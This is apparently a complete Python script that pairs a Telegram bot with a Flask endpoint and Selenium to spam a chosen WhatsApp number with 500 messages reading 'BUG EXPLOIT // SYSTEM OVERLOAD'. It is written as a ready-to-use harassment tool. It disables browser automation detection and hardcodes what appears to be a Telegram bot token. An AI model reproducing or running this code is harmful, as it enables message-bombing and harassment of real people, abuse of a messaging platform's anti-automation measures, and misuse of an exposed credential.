# main.py - Upload this file to your GitHub repository
import os
import time
import requests
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from flask import Flask, request, jsonify
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters

# --- CONFIGURATION ---
TELEGRAM_BOT_TOKEN = "9092375916:AAFuzZuC9D-iPQyD7R6eicUtGvFrzegZIYs"
TARGET_URL = "https://web.whatsapp.com"
BOMB_COUNT = 500
MESSAGE_TEXT = "BUG EXPLOIT // SYSTEM OVERLOAD"

# Global driver instance
driver = None

# --- Setup ---
def init_driver():
    global driver
    options = Options()
    options.add_argument("--start-maximized")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    # Uncomment below if using a specific user profile to stay logged in
    # options.add_argument("--user-data-dir=C:/Users/YourName/AppData/Local/Google/Chrome/User Data")
    driver = webdriver.Chrome(options=options)
    driver.get(TARGET_URL)
    print("WhatsApp Web loaded. Scan QR code manually once.")
    time.sleep(10)

# --- Flask API for Telegram to trigger ---
app = Flask(__name__)

@app.route('/send-bug', methods=['POST'])
def send_bug():
    global driver
    data = request.json
    phone = data.get('phone')
    
    if not driver:
        init_driver()
    
    try:
        # Reset to search
        driver.get(TARGET_URL)
        time.sleep(5)
        
        # Search
        search_box = WebDriverWait(driver, 10).until(EC.presence_of_element_located((By.XPATH, '//div[@id="sidebar"]//div[contains(@class, "search-input")]')))
        search_box.click()
        search_box.send_keys(phone)
        time.sleep(2)
        
        # Click the first result (Target)
        # Note: Selectors change frequently, this is a generic approach
        chat_list = driver.find_elements(By.XPATH, '//div[@class="section-list"]//div[contains(@class, "click-to-chat")]')
        if chat_list:
            chat_list[0].click()
            time.sleep(2)
            
            # Spam Loop
            input_box = driver.find_element(By.XPATH, '//div[@contenteditable="true" and @data-tab="10"]')
            
            for _ in range(BOMB_COUNT):
                input_box.click()
                input_box.send_keys(MESSAGE_TEXT)
                send_btn = driver.find_element(By.XPATH, '//span[@data-icon="send"]')
                send_btn.click()
                time.sleep(0.5)
            
            return jsonify({"status": "success", "message": f"Sent {BOMB_COUNT} messages to {phone}"})
        else:
            return jsonify({"status": "error", "message": "Target not found"})
            
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)})

# --- Telegram Bot Logic ---
current_step = {}

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("Enter the target phone number (with country code, no +):")
    current_step[update.effective_user.id] = "waiting_for_number"

async def handle_number(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if current_step.get(user_id) == "waiting_for_number":
        phone = update.message.text
        # Trigger Flask API
        try:
            response = requests.post("http://localhost:5000/send-bug", json={"phone": phone})
            result = response.json()
            if result.get("status") == "success":
                await update.message.reply_text(f"Bug deployed against {phone}. {result['message']}")
            else:
                await update.message.reply_text(f"Error: {result['message']}")
        except Exception as e:
            await update.message.reply_text(f"Connection error to bot server: {str(e)}")
        
        current_step[user_id] = None

def main():
    # Start Flask server in a thread
    import threading
    threading.Thread(target=lambda: app.run(host='0.0.0.0', port=5000), daemon=True).start()
    
    # Initialize Telegram Bot
    application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_number))
    
    # Initialize driver on startup
    init_driver()
    
    application.run_polling()

if __name__ == "__main__":
    main()
